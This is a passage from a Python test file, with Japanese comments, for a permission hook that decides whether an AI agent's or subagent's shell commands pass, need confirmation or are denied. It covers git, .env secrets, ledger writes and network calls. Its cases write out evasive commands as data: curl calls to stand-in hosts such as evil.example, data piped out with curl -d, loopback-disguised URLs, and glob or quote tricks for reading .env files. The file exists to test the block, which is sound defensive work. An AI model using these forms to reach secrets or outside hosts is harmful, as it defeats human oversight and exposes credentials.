    ("GIT-04", "Bash", None, "git branch -D feature/x", "ask", False),
    ("GIT-05", "Bash", None, "git push --force-with-lease origin feature/x", "ask", False),
    ("GIT-01", "Bash", "tester", "git checkout -- ledger/tasks/T.yaml", "deny", True),
    ("GIT-03", "Bash", "dev-worker", "git stash drop -q", "deny", True),
    ("GIT-01", "Bash", None, f'WT="{SCRATCH}/wt"; cd "$WT" && git checkout -- .', "pass", False),   # 一時の置き場所の中
    ("GIT-02", "Bash", None, f'git -C "{SCRATCH}/wt" restore src/a.py', "pass", False),
    ("GIT-02", "Bash", None, "git restore --staged src/app/a.py", "pass", False),          # 取り消すのは索引だけ
    ("GIT-01", "Bash", None, "git checkout main", "pass", False),
    ("GIT-01", "Bash", None, "git checkout -b feature/x", "pass", False),
    # GIT-06：作業ツリーの変更を退避・書き戻す git stash（同じ作業ツリーの別のセッションの変更まで動かす）。メインも deny（main_action）
    ("GIT-06", "Bash", None, "git stash", "deny", False),
    ("GIT-06", "Bash", None, "git stash push -u -m before-sync", "deny", False),
    ("GIT-06", "Bash", None, "git stash save wip", "deny", False),
    ("GIT-06", "Bash", None, "git stash -u", "deny", False),                                  # オプションだけ（push と同じ）
    ("GIT-06", "Bash", None, "git stash pop", "deny", False),
    ("GIT-06", "Bash", None, "git stash apply stash@{1}", "deny", False),
    ("GIT-06", "Bash", None, "git stash branch fix-x", "deny", False),
    ("GIT-06", "Bash", None, "git -C . stash pop", "deny", False),                            # git と stash の間のオプション
    ("GIT-06", "Bash", None, "git --no-pager stash", "deny", False),
    ("GIT-06", "Bash", None, 'git status && git stash push -- . ":(exclude)ledger"', "deny", False),   # 連結の2つ目（以前の recover の案内の形）
    ("GIT-06", "PowerShell", None, "git stash pop", "deny", False),
    ("GIT-06", "Bash", "dev-worker", "git stash", "deny", True),
    ("GIT-06", "Bash", "tester", "git stash push -m x", "deny", True),
    ("GIT-06", "Bash", "general-purpose", "git stash", "deny", False),                       # 対話のサブエージェント
    # recover の「捨てる」の案内（stash の代わりに、退避用の枝へコミットする）は、Hook に止められない。退避用の枝の削除は GIT-04 の確認
    ("GIT-06", "Bash", None, "git switch -c recover/EXEC-DEV-1-01-01", "pass", False),
    ("GIT-06", "Bash", None, 'git add -A -- . ":(exclude)ledger"', "pass", False),
    ("GIT-04", "Bash", None, "git branch -D recover/EXEC-DEV-1-01-01", "ask", False),
    ("GIT-06", "Bash", None, "git stash list", "pass", False),                                # 読むだけ
    ("GIT-06", "Bash", None, "git stash show -p stash@{0}", "pass", False),
    ("GIT-06", "Bash", None, "git log --oneline --grep stash", "pass", False),                # stash がサブコマンドでない
    ("GIT-06", "Bash", None, 'git commit -m "git stash pop を使わない"', "pass", False),       # 実行されない文字列
    ("GIT-06", "Bash", None, f'git -C "{SCRATCH}/wt" stash', "pass", False),                 # 一時の置き場所の中
    ("GIT-03", "Bash", None, "git stash drop stash@{0}", "ask", False),                       # drop は GIT-03 のまま（GIT-06 にしない）
    ("GIT-04", "Bash", None, "git branch -d feature/x", "pass", False),                       # -d は統合済みの枝だけ消す
    ("NET-01", "Bash", None, "git push origin feature/x", "ask", False),     # 危険な push ではない。宛先（origin）がループバックと読めない外部通信として確認
    # --- 2-8 .env：メインは ask、サブエージェントのBashは deny（雛形の *.example は通す） ---
    ("ENV-01", "Bash", None, "grep DATABASE src/backend/.env", "ask", False),
    ("ENV-02", "Bash", "dev-worker", "cat .env | grep DATABASE", "deny", True),
    ("ENV-02", "Bash", "tester", "python -c \"from dotenv import dotenv_values; print(dotenv_values('.env'))\"", "deny", True),
    ("ENV-02", "Bash", "general-purpose", "cat src/backend/.env", "deny", False),
    ("ENV-02", "Bash", "tester", "cat src/frontend/.env.local.example", "pass", True),
    ("ENV-01", "Bash", None, "cat .env.example", "pass", False),
    ("ENV-01", "Bash", None, "grep -n process.env src/frontend/lib/a.ts", "pass", False),
    # --- 2-8 の穴：.env の名前を、シェルの glob・波括弧・大文字で書く形（6a 順4）。名前を直接書く形と同じ扱い ---
    ("ENV-01", "Bash", None, "cat .e*", "ask", False),
    ("ENV-01", "Bash", None, "cat .en?", "ask", False),
    ("ENV-01", "Bash", None, "cat src/backend/.e*", "ask", False),
    ("ENV-01", "PowerShell", None, "Get-Content src\\backend\\.e*", "ask", False),
    ("ENV-02", "Bash", "tester", "cat src\\backend\\.en?", "deny", True),
    ("ENV-01", "Bash", None, "find . -name '.env*' -exec cat {} +", "ask", False),
    ("ENV-01", "Bash", None, "grep -r PAT . --include='.env*'", "ask", False),
    ("ENV-01", "Bash", None, "cat ~/.env.te*", "ask", False),
    ("ENV-01", "Bash", None, "cat .env.*", "ask", False),
    ("ENV-01", "Bash", None, "cat .en{v,}", "ask", False),
    ("ENV-01", "Bash", None, "cat {.env,x}", "ask", False),
    ("ENV-01", "Bash", None, "cat .ENV", "ask", False),
    ("ENV-01", "Bash", None, "cat .e\"\"nv", "ask", False),
    ("ENV-02", "Bash", "tester", "cat '.e'nv", "deny", True),
    ("ENV-01", "Bash", None, "cat .EN*", "ask", False),
    ("ENV-01", "PowerShell", None, "Get-Content .e*", "ask", False),
    ("ENV-02", "Bash", "dev-worker", "cat .e*", "deny", True),
    ("ENV-02", "Bash", "tester", "find . -name '.env*' -exec cat {} +", "deny", True),
    ("ENV-02", "Bash", "general-purpose", "grep -r PAT . --include='.env*'", "deny", False),
    ("ENV-01", "Bash", None, "cat .eslintrc", "pass", False),
    ("ENV-01", "Bash", None, "cat .eslintrc*", "pass", False),
    ("ENV-01", "Bash", None, "ls -a", "pass", False),
    ("ENV-01", "Bash", None, "ls -a .*", "pass", False),
    ("ENV-01", "Bash", None, "cat .env.example", "pass", False),
    ("ENV-01", "Bash", None, "cat .env*.example", "pass", False),
    # 引用符を除いて語をつなぐとき、Python のリスト・引数の区切りまで巻き込まない（雛形は通す）
    ("ENV-01", "Bash", None,
     "python -c \"import subprocess; subprocess.run(['git','diff','--','src/backend/.env.example'],capture_output=True)\"",
     "pass", False),
    ("ENV-02", "Bash", "tester", "python -c \"print(['a','src/backend/.env.example'])\"", "pass", True),
    ("ENV-01", "Bash", None, "python -c \"print(['x','.e*'])\"", "ask", False),
    ("ENV-01", "Bash", None, "grep -rn process.env src/*.ts", "pass", False),
    ("ENV-02", "Bash", "tester", "cat .eslintrc*", "pass", True),
    # --- 2-3 台帳：メインのBashでの書き込みは、台帳の理由の確認（1回） ---
    ("LED-01", "Bash", None, "python - <<'E'\nopen('ledger/tasks/T.yaml','w').write('x')\nE", "ask", False),
    ("LED-01", "Bash", None, "python tools/ledger.py show T-1 > runs/show.txt", "pass", False),
    # --- 6a 順4 project_state.yml：工程の切り替えを、各工程のスキルの「フェーズを終える」の Step を通さずに行わない（確認） ---
    ("STA-01", "Bash", None, "python - <<'E'\nopen('project_state.yml','w').write('x')\nE", "ask", False),
    ("STA-01", "Bash", None, "sed -i 's/a/b/' project_state.yml", "ask", False),
    ("STA-01", "PowerShell", None, "Set-Content project_state.yml 'x'", "ask", False),
    ("STA-01", "Bash", None, "cat project_state.yml", "pass", False),
    ("STA-01", "Bash", None, "git diff project_state.yml", "pass", False),
    ("STA-01", "Bash", None, "grep -n 現在の工程 project_state.yml", "pass", False),
    # --- 6a 順4 RM-16：台帳を書き換える ledger.py のコマンドの出力を、切る道具へ流す呼び出しは確認（途中で止まった取り込みに気づくため） ---
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan runs/plans/x.yaml 2>&1 | tail -20", "deny", False),
    ("LED-02", "Bash", None, "python tools/ledger.py run F-1 T-1 | head -50", "deny", False),
    ("LED-02", "Bash", None, "cd /x && python tools/ledger.py record-gate F-1 --method m --by S | head", "deny", False),
    ("LED-02", "Bash", None, "export PYTHONUTF8=1; timeout 590 python tools/ledger.py run-review F-1 | head", "deny", False),
    ("LED-02", "Bash", None, ".venv/Scripts/python.exe tools/ledger.py stale | head", "deny", False),
    ("LED-02", "Bash", None, "python tools/ledger.py resolve-finding RVF-1 --by S | sed -n '1,20p'", "deny", False),
    ("LED-02", "Bash", None, "python tools/ledger.py triage-adversary F-1 | awk '{print $1}'", "deny", False),
    ("LED-02", "Bash", None, "python tools/ledger.py validate T-1 | cut -c1-80", "deny", False),
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan x.yaml | grep -E 'ok|エラー'", "deny", False),
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan x.yaml | tee out.txt | tail -5", "deny", False),
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan x.yaml |& tail", "deny", False),
    ("LED-02", "Bash", None, "python tools/ledger.py brand-new-subcommand | tail", "deny", False),       # 分類されていない＝書き換える側
    ("LED-02", "Bash", None, 'bash -c "python tools/ledger.py import-plan x.yaml | tail"', "deny", False),
    ("LED-02", "Bash", None, 'bash -c "python tools/ledger.py import-plan x.yaml" | tail', "deny", False),
    ("LED-02", "PowerShell", None, "python tools\\ledger.py import-plan x.yaml 2>&1 | Select-Object -First 20", "deny", False),
    ("LED-02", "PowerShell", None, "python tools\\ledger.py validate T-1 | Select-Object -Last 5", "deny", False),
    ("LED-02", "PowerShell", None, "python tools\\ledger.py validate T-1 | Select-String エラー", "deny", False),
    ("LED-02", "Bash", None, "python tools/ledger.py show feature F-1 | head -40", "pass", False),          # 読み取り
    ("LED-02", "Bash", None, "python tools/ledger.py gaps --decision DEC-1 | head", "pass", False),
    ("LED-02", "Bash", None, "python tools/ledger.py it-board | tail -20", "pass", False),                  # runs/ にだけ書く
    ("LED-02", "PowerShell", None, "python tools\\ledger.py show task T-1 | Select-Object -First 5", "pass", False),
    ("LED-02", "PowerShell", None, "python tools\\ledger.py validate T-1 | Select-Object -Property Name", "pass", False),   # 行を切らない
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan --help | head", "pass", False),
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan x.yaml 2>&1", "pass", False),             # 切らない
    # 拒否の理由が案内する手順：書き出す → ファイルを全部読む（どちらも通る）
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan x.yaml > runs/out.txt 2>&1", "pass", False),
    ("LED-02", "PowerShell", None, "python tools\\ledger.py import-plan x.yaml > runs\\out.txt 2>&1", "pass", False),
    ("LED-02", "Bash", None, "cat runs/out.txt", "pass", False),
    # 終了コードは画面に出す（通る）。ファイルへ追記すると、書き換えの確認（RW-04）になる（2026-10-22〜11-02 に12件。P4）
    ("LED-02", "Bash", None, 'python tools/ledger.py import-plan x.yaml > runs/out.txt 2>&1; echo "exit=$?"', "pass", False),
    ("RW-04", "Bash", None, 'python tools/ledger.py import-plan x.yaml > runs/out.txt 2>&1; echo "exit=$?" >> runs/out.txt', "ask", False),
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan x.yaml | tee out.txt", "pass", False),
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan x.yaml; git log | head", "pass", False),   # ; は別の文
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan x.yaml || head -3 log.txt", "pass", False),  # || は「または」
    ("LED-02", "Bash", None, "python tools/ledger.py import-plan x.yaml && echo done | tail", "pass", False),
    ("LED-02", "Bash", None, "git log --oneline | head", "pass", False),
    ("LED-02", "Bash", None, "cat tools/ledger.py | head", "pass", False),
    ("LED-02", "Bash", None, 'git commit -m "ledger.py import-plan | tail を確認にする"', "pass", False),   # 実行されない文字列
    ("LED-02", "Bash", "tester", "python tools/ledger.py import-plan x.yaml | tail", "pass", True),       # サブエージェントは対象外
    # --- 6a 順4 NET-01：外部通信。サブエージェントはループバック（127.0.0.1・localhost・::1）だけ（それ以外は拒否）、
    #     メインはループバックと許可リスト（project_scope.yaml の network_allow）以外の外部宛は確認 ---
    # サブエージェント：外部宛・読み取れない宛は拒否
    ("NET-01", "Bash", "integration-tester", "curl https://example.com/x", "deny", True),
    ("NET-01", "Bash", "integration-tester", "curl -s https://example.com/x", "deny", True),
    ("NET-01", "Bash", "tester", "wget https://example.com/x", "deny", True),
    ("NET-01", "Bash", "tester", "curl.exe https://example.com/x", "deny", True),
    ("NET-01", "Bash", "tester", "CURL https://example.com/x", "deny", True),
    ("NET-01", "Bash", "tester", "curl example.com/x", "deny", True),                                # スキームの無い外部宛
    ("NET-01", "Bash", "general-purpose", "curl https://example.com/x", "deny", False),              # 対話のサブエージェントも
    ("NET-01", "PowerShell", "tester", "Invoke-WebRequest https://example.com/x", "deny", True),
    ("NET-01", "PowerShell", "tester", "iwr https://example.com/x", "deny", True),
    ("NET-01", "PowerShell", "tester", "irm -Uri https://example.com/api -Method Post", "deny", True),
    ("NET-01", "Bash", "tester", "git push origin main", "deny", True),
    ("NET-01", "Bash", "tester", "git clone https://example.com/r.git", "deny", True),
    ("NET-01", "Bash", "tester", "git fetch origin", "deny", True),
    ("NET-01", "Bash", "tester", "git fetch", "deny", True),                                         # 既定のリモート
    ("NET-01", "Bash", "tester", "git pull", "deny", True),
    ("NET-01", "Bash", "tester", "git ls-remote origin", "deny", True),
    ("NET-01", "Bash", "tester", "git -C x fetch", "deny", True),
    ("NET-01", "Bash", "tester", "git fetch git@example.com:org/r.git", "deny", True),              # scp 形式
    # 「誤って通す」入力：ループバックに見えて、実際は外部
    ("NET-01", "Bash", "tester", "curl http://127.0.0.1.example.com/", "deny", True),
    ("NET-01", "Bash", "tester", "curl http://localhost@evil.example/", "deny", True),               # userinfo の後ろが宛先
    ("NET-01", "Bash", "tester", "curl http://localhost.evil.example/", "deny", True),
    ("NET-01", "Bash", "tester", "curl localhost:80 evil.example", "deny", True),                    # 宛先が2つ
    ("NET-01", "Bash", "tester", "curl http://localhost:8000/ http://evil.example/", "deny", True),
    ("NET-01", "Bash", "tester", "curl $URL", "deny", True),                                          # 変数で与える
    ("NET-01", "Bash", "tester", "curl -s $URL", "deny", True),
    ("NET-01", "Bash", "tester", "curl http://$HOST:8000/", "deny", True),
    ("NET-01", "Bash", "tester", "curl --resolve localhost:80:1.2.3.4 http://localhost/", "deny", True),
    ("NET-01", "Bash", "tester", "curl --connect-to localhost:80:evil.example:80 http://localhost/", "deny", True),
    ("NET-01", "Bash", "tester", "curl -K cfg.txt", "deny", True),                                    # 設定ファイルの中の宛先は読めない
    ("NET-01", "Bash", "tester", "curl --config cfg.txt http://localhost:8000/", "deny", True),
    ("NET-01", "Bash", "tester", "curl -x http://127.0.0.1:8888 http://localhost:8000/", "deny", True),   # 経由先を変える
    ("NET-01", "Bash", "tester", "curl --proxy http://127.0.0.1:8888 http://localhost:8000/", "deny", True),
    ("NET-01", "Bash", "tester", "curl", "deny", True),                                               # 宛先が1つも取れない
    ("NET-01", "Bash", "tester", "wget -i urls.txt", "deny", True),
    ("NET-01", "Bash", "tester", "wget -e use_proxy=yes http://localhost:8000/", "deny", True),
    ("NET-01", "PowerShell", "tester", "Invoke-WebRequest -Uri $u", "deny", True),
    ("NET-01", "PowerShell", "tester", "Invoke-WebRequest -Uri http://localhost:8000/ -Proxy http://127.0.0.1:8888", "deny", True),
    ("NET-01", "PowerShell", "tester", "iwr http://localhost:8000/ ; iwr http://evil.example/", "deny", True),
    # 区切り・入れ子の中も読む
    ("NET-01", "Bash", "tester", 'bash -c "curl https://example.com/x"', "deny", True),
    ("NET-01", "Bash", "tester", "cd x && curl https://example.com/x", "deny", True),
    ("NET-01", "Bash", "tester", "echo x | curl -d @- https://example.com/x", "deny", True),
    ("NET-01", "Bash", "tester", "timeout 10 curl https://example.com/x", "deny", True),
    ("NET-01", "Bash", "tester", "echo u | xargs -n1 curl https://example.com/x", "deny", True),
    ("NET-01", "Bash", "tester", "sudo curl https://example.com/x", "deny", True),
    ("NET-01", "Bash", "integration-tester", "echo u | xargs curl -s http://127.0.0.1:8000/x", "pass", True),
    ("NET-01", "Bash", "tester", "export A=1; curl https://example.com/x", "deny", True),
    # サブエージェント：ループバックは通す（integration-tester のローカルの確認が止まらない）
    ("NET-01", "Bash", "integration-tester", "curl -sk https://localhost:9444/health", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl http://127.0.0.1:8000/health", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:8000/health", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl -H 'Authorization: Bearer x' -X POST -d '{\"a\":1}' http://localhost:8000/api", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl --max-time 1.5 http://localhost:8000/", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl http://[::1]:8000/", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl http://LOCALHOST:8000/", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl -o out.txt http://localhost:8000/x", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl localhost:8000/x", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl -b \"$COOKIE\" http://127.0.0.1:8000/x", "pass", True),   # 値を取るオプションの値
    ("NET-01", "Bash", "integration-tester", "curl --noproxy '*' http://127.0.0.1:8099/x", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl --cacert tests/ca.pem https://localhost:9444/x", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl -F file=@a.json http://localhost:8000/up", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl http://localhost:$PORT/health", "pass", True),     # 変数が宛先のホストでない
    ("NET-01", "Bash", "integration-tester", "URL=http://127.0.0.1:8000; curl $URL/health", "pass", True),   # 同じコマンドの代入は展開する
    ("NET-01", "Bash", "integration-tester", "(python -m http.server 8934 &) ; sleep 1; curl -s http://127.0.0.1:8934/x", "pass", True),
    ("NET-01", "Bash", "integration-tester", "wget -qO- http://127.0.0.1:8000/x", "pass", True),
    ("NET-01", "Bash", "integration-tester", "curl --version", "pass", True),
    ("NET-01", "PowerShell", "integration-tester", "Invoke-WebRequest -Uri http://localhost:8000/health -UseBasicParsing", "pass", True),
    ("NET-01", "PowerShell", "integration-tester", "Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api -Body '{}'", "pass", True),
    ("NET-01", "PowerShell", "integration-tester", "$u='http://localhost:8000'; iwr $u", "pass", True),
    ("NET-01", "PowerShell", "integration-tester", "iwr http://localhost:8000/x -OutFile out.html", "pass", True),
    ("NET-01", "Bash", "tester", "git fetch .", "pass", True),                                        # ローカルのリポジトリ
    ("NET-01", "Bash", "tester", "git -C ../wt fetch . master:master", "pass", True),
    ("NET-01", "Bash", "tester", "git clone ../repo work", "pass", True),
    ("NET-01", "Bash", "tester", "git clone file:///tmp/repo work", "pass", True),
    ("NET-01", "Bash", "tester", "git clone http://127.0.0.1:3000/r.git", "pass", True),
    ("NET-01", "Bash", "tester", "git push file:///tmp/bare main", "pass", True),
    # スクリプトのヒアドキュメントの本文は、シェルが実行しない（引用符が閉じていない行を、コマンドと読み違えない）。シェルへ渡す本文は実行される
    ("NET-01", "Bash", "tester", "python - <<'EOF'\nc=\"echo curl https://example.com/x\"\nprint(c)\nEOF", "pass", True),
    ("NET-01", "Bash", "tester", "python - <<'EOF'\nprint('x')\nEOF\ncurl https://example.com/x", "deny", True),
    ("NET-01", "Bash", "tester", "bash <<'EOF'\ncurl https://example.com/x\nEOF", "deny", True),
    ("NET-01", "Bash", "tester", "cat <<'EOF' | sh\ncurl https://example.com/x\nEOF", "deny", True),
    ("LED-02", "Bash", None, "cat <<'EOF'\npython tools/ledger.py import-plan x | tail\nEOF", "pass", False),     # 文書を表示するだけ
    ("NET-01", "Bash", "tester", "cat <<'EOF'\ncurl https://example.com/x\nEOF", "pass", True),
    ("LED-02", "Bash", None, "bash <<'EOF'\npython tools/ledger.py import-plan x | tail\nEOF", "deny", False),
    # 許可の宛先（project_scope.yaml の network_allow）：宛先×誰が
    ("NET-01", "Bash", "ticket-manager", "curl https://allowed.example/x", "pass", True),
    ("NET-01", "Bash", "ticket-manager", "curl https://ALLOWED.example:8443/x", "pass", True),         # 大文字・ポートは区別しない
    ("NET-01", "Bash", "ticket-manager", "git push https://allowed.example/r.git main", "pass", True),
    ("NET-01", "PowerShell", "ticket-manager", "Invoke-RestMethod -Uri https://allowed.example/api -Method Post", "pass", True),
    ("NET-01", "Bash", "tester", "curl https://allowed.example/x", "deny", True),                     # 許可の項目に、この人がいない
    ("NET-01", "Bash", "ticket-manager", "curl https://other.example/x", "deny", True),               # 許可の宛先ではない
    ("NET-01", "Bash", "ticket-manager", "curl https://allowed.example.evil.test/x", "deny", True),    # 前方一致では通さない
    ("NET-01", "Bash", "ticket-manager", "curl https://allowed.example@evil.example/x", "deny", True),
    ("NET-01", "Bash", "ticket-manager", "curl https://allowed.example/x https://other.example/y", "deny", True),
    ("NET-01", "Bash", "tester", "curl https://any.example/x", "pass", True),                          # agents: ["*"]
    ("NET-01", "Bash", None, "curl https://allowed.example/x", "pass", False),                         # agents に main
    ("NET-01", "Bash", None, "curl https://other.example/x", "ask", False),
    # 通信ではない
    ("NET-01", "Bash", "tester", "git status", "pass", True),
    ("NET-01", "Bash", "tester", "git log --oneline | head", "pass", True),
    ("NET-01", "Bash", "tester", "git remote -v", "pass", True),
    ("NET-01", "Bash", "tester", "git log --oneline --grep push", "pass", True),   # push の語を含むが、push のサブコマンドではない（stash push は GIT-06 で先に止まる）
    ("NET-01", "Bash", "tester", "grep curl README.md", "pass", True),
    ("NET-01", "Bash", "tester", "cat docs/curl-usage.md", "pass", True),
    ("NET-01", "Bash", "tester", 'echo "curl https://example.com/x"', "pass", True),                  # 実行されない文字列
    ("NET-01", "Bash", "tester", 'git commit -m "curl https://example.com/x を使う"', "pass", True),
    ("NET-01", "Bash", "tester", "npm test", "pass", True),
    # メイン：ループバックは通し、外部宛は確認
    ("NET-01", "Bash", None, "curl https://example.com/x", "ask", False),
    ("NET-01", "Bash", None, "curl -s -x http://172.25.3.32:19999 https://api.anthropic.com/", "ask", False),
    ("NET-01", "Bash", None, "git push origin main", "ask", False),
    ("NET-01", "Bash", None, "git pull", "ask", False),
    ("NET-01", "PowerShell", None, "Invoke-WebRequest https://example.com/x", "ask", False),
    ("NET-01", "Bash", None, "curl http://localhost@evil.example/", "ask", False),
    ("NET-01", "Bash", None, "curl $URL", "ask", False),
    ("NET-01", "Bash", None, "curl -sk https://localhost:9444/health", "pass", False),
    ("NET-01", "Bash", None, "curl -X POST https://localhost:9444/_control/persona -H 'content-type: application/json' -d '{\"persona\":\"manager\"}'", "pass", False),
    ("NET-01", "Bash", None, "curl -s -o /dev/null -D - --noproxy '*' \"http://127.0.0.1:3099/api/auth/login\"", "pass", False),
    ("NET-01", "Bash", None, "git fetch . 2>/dev/null; git log --oneline master -5", "pass", False),
    ("NET-01", "Bash", None, "git -C D:\\dev\\wt_pg02 fetch . master:master 2>$null", "pass", False),
    ("NET-01", "Bash", None, "git status", "pass", False),
    # --- 2-1 メインのシェルでの書き換え：リポジトリの中は deny（Python のスクリプトも、書き込み先がリポジトリの中と読み取れれば deny。P2） ---
    ("RW-03", "Bash", None, "sed -i 's/a/b/' docs/a.md", "deny", False),
    ("RW-01", "Bash", None, "cat >> tools/tests/t.py <<'E'\nx = 1\nE", "deny", False),
    ("RW-04", "Bash", None, "echo x > docs/a.md", "deny", False),
    ("RW-04", "Bash", None, f'echo x > "{REPO_FILE}"', "deny", False),                       # 絶対パスでもリポジトリの中
    ("RW-05", "PowerShell", None, "Set-Content -Path docs/a.md -Value x", "deny", False),
    ("RW-02", "Bash", None, "python - <<'E'\nopen('docs/a.md','w').write('x')\nE", "deny", False),
    # スクリプトの中の単純な代入（名前 = '文字列' / Path('文字列')）を経由した書き込み先も読む（記録の大半がこの形。P2）
    ("RW-02", "Bash", None, "python - <<'E'\np='tools/x.py'\ns=open(p,encoding='utf-8').read()\nopen(p,'w',encoding='utf-8',newline='').write(s)\nE", "deny", False),
    ("RW-02", "Bash", None, "python -c \"p = 'docs/a.md'; open(p, 'w').write('x')\"", "deny", False),
    ("RW-02", "Bash", None, "python - <<'E'\nfrom pathlib import Path\nf = Path('docs/a.md')\nf.write_text('x')\nE", "deny", False),
    ("RW-02", "Bash", None, "python - <<'E'\nimport pathlib\nf = pathlib.Path(\"docs/a.md\")\nf.write_text('x')\nE", "deny", False),
    ("RW-02", "Bash", None, "python - <<'E'\nfrom pathlib import Path\nn='docs/a.md'\nPath(n).write_text('x')\nE", "deny", False),
    ("RW-02", "Bash", None, "cd docs && python -c \"p='a.md'; open(p,'w').write('x')\"", "deny", False),
    ("LED-01", "Bash", None, "python - <<'E'\nimport yaml\np='ledger/features/F.yaml'\nd=yaml.safe_load(open(p,encoding='utf-8'))\nyaml.safe_dump(d,open(p,'w',encoding='utf-8'))\nE", "ask", False),
    ("RW-02", "Bash", None, f"python - <<'E'\np='{SCRATCH}/x.py'\nopen(p,'w').write('x')\nE", "pass", False),   # 一時の置き場所
    ("RW-02", "Bash", None, "python - <<'E'\nimport os\np=os.environ['TEMP']+'/mut.py'\nopen(p,'w').write('x')\nE", "ask", False),   # 組み立てた先は読めない
    ("RW-02", "Bash", None, "python - <<'E'\np='docs/a.md'\nprint(open(p,encoding='utf-8').read())\nE", "pass", False),        # 読むだけ
    ("RW-02", "Bash", None, "python - <<'E'\nif p == 'docs/a.md':\n    pass\nopen(q,'w').write('x')\nE", "ask", False),      # 比較は代入ではない
    ("RW-02", "Bash", None, "python - <<'E'\np='docs/a.md'\nself.p.write_text('x')\nE", "ask", False),                     # 属性は名前と取り違えない
    ("RW-04", "Bash", None, "echo exit=1 >> runs/run_review.log", "ask", False),            # runs/ は確認のまま
    ("RW-04", "Bash", None, "echo x >> ~/.claude/memory/MEMORY.md", "ask", False),          # リポジトリの外（一時の置き場所でない）
    ("RW-04", "Bash", None, "echo x > $LOGFILE", "ask", False),                             # 書き込み先を読み取れない
    ("RW-04", "Bash", None, "cd /tmp && echo x > a.txt", "pass", False),                    # cd した先が一時の置き場所
    ("RW-03", "Bash", "dev-worker", "sed -i s/a/b/ src/app/a.py", "pass", True),             # サブエージェントは対象外
    # 振り返りP1：リポジトリの中へ書くのがスクリプトで、echo は一時の置き場所へ書く → スクリプトの規則で判定（P2 で拒否）
    ("RW-02", "Bash", None, "python - <<'E'\nopen('docs/a.md','w').write('x')\nE\necho done > /tmp/y.txt", "deny", False),
    # --- 振り返りG1：サブエージェントのBashでの、台帳・仕組み自身（protected_by_all_agents）への書き込みは拒否 ---
    ("PRT-01", "Bash", "dev-worker", "echo status: closed > ledger/tasks/T.yaml", "deny", True),
    ("PRT-01", "Bash", "dev-worker", "cp /tmp/x.yaml ledger/tasks/T.yaml", "deny", True),
    ("PRT-01", "Bash", "tester", "sed -i s/a/b/ .claude/hooks/policy.yaml", "deny", True),
    ("PRT-01", "Bash", "dev-worker", "mv src/app/a.py tools/x.py", "deny", True),
    ("PRT-01", "PowerShell", "general-purpose", "Copy-Item C:\\tmp\\x.yaml -Destination ledger\\tasks\\T.yaml", "deny", False),
    ("PRT-01", "Bash", "dev-worker", "echo x > src/app/out.txt", "pass", True),
    ("PRT-01", "Bash", "dev-worker", "cp ledger/tasks/T.yaml /tmp/x.yaml", "pass", True),      # 台帳から読むだけ
]

# --- 6a 順6：独立のレビューで見つかった、NET-01・LED-02・ENV の誤判定の直し ---
# integration-tester（サブエージェント）の正当な形（誤って止めない）と、外部・禁止の形（誤って通さない）。
# 正当な形は、サブエージェントでもメインでも通る。外部の形は、サブエージェントは拒否、メインは確認。
_IT = "integration-tester"
_NET_LEGIT_BASH = [
    "curl -s http://localhost:8000/x 2>&1", "curl -s http://localhost:8000/x 2>/dev/null", "curl -s http://localhost:8000/x > out.txt",
    "curl -s http://localhost:8000/x >> out.txt", "curl -s http://localhost:8000/x &>/dev/null", "curl -s http://localhost:8000/x >/dev/null 2>&1",
    "curl -s -X POST --data-binary @body.json http://localhost:8000/x < /dev/null", "curl -s -v http://localhost:8000/x 2>&1 | grep HTTP",
    "curl -s http://localhost:8000/x | jq .id", "wget -qO- http://localhost:8000/x 2>&1",
    "curl -s -d'{\"a\": 1}' http://localhost:8000/x", "curl -s --data='{\"a\": 1}' http://localhost:8000/x", "curl -s -H\"A: b\" http://localhost:8000/x",
    "curl -s -H'A: b' http://localhost:8000/x", "curl -s --header='A: b' http://localhost:8000/x", "wget --post-data='a b' http://localhost:8000/x",
    "curl -s \\\n  http://localhost:8000/x", "curl -s -X POST \\\n  -H 'content-type: application/json' \\\n  -d '{\"a\": 1}' \\\n  http://localhost:8000/x",
    "curl -s --etag-save e.txt http://localhost:8000/x", "curl -s --happy-eyeballs-timeout-ms 100 http://localhost:8000/x",
    "curl -s http://localhost:8000/x <<< '{\"a\":1}'",
    "STATUS=$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:8000/health)", "[ \"$(curl -s http://127.0.0.1:8000/health)\" = ok ]",
    "if curl -s http://127.0.0.1:8000/health; then echo ok; fi", "timeout -s KILL 5 curl -s http://127.0.0.1:8000/health",
    "curl --help all", "curl -V http://example.com/x",                                       # 通信をしない（表示して終わる）
    "curl -s --max-t 5 http://localhost:8000/x", "curl -s --data-b @x.json http://localhost:8000/x",   # 値を取る長いオプションの略記
]
_NET_LEGIT_PS = [
    "$r = Invoke-RestMethod -Uri http://localhost:8000/x; $r.id", "$r = iwr http://localhost:8000", "(iwr http://localhost:8000/x).StatusCode",
    "Invoke-RestMethod -Uri \"http://localhost:8000/x\" -Headers @{Authorization=\"Bearer x\"}", "iwr http://localhost:8000 -Headers @{A='b c'}",
    "irm http://localhost:8000/x -Method Post -Body (ConvertTo-Json @{a=1})", "Invoke-WebRequest -Uri http://localhost:8000/x 2>&1",
    "Invoke-WebRequest http://localhost:8000/x > out.txt", "if ($true) { iwr http://localhost:8000/x }",
]
_NET_EVIL_BASH = [
    "x=$(curl -s http://evil.example)", "echo `curl -s http://evil.example`", "echo \"$(curl -s http://evil.example)\"",
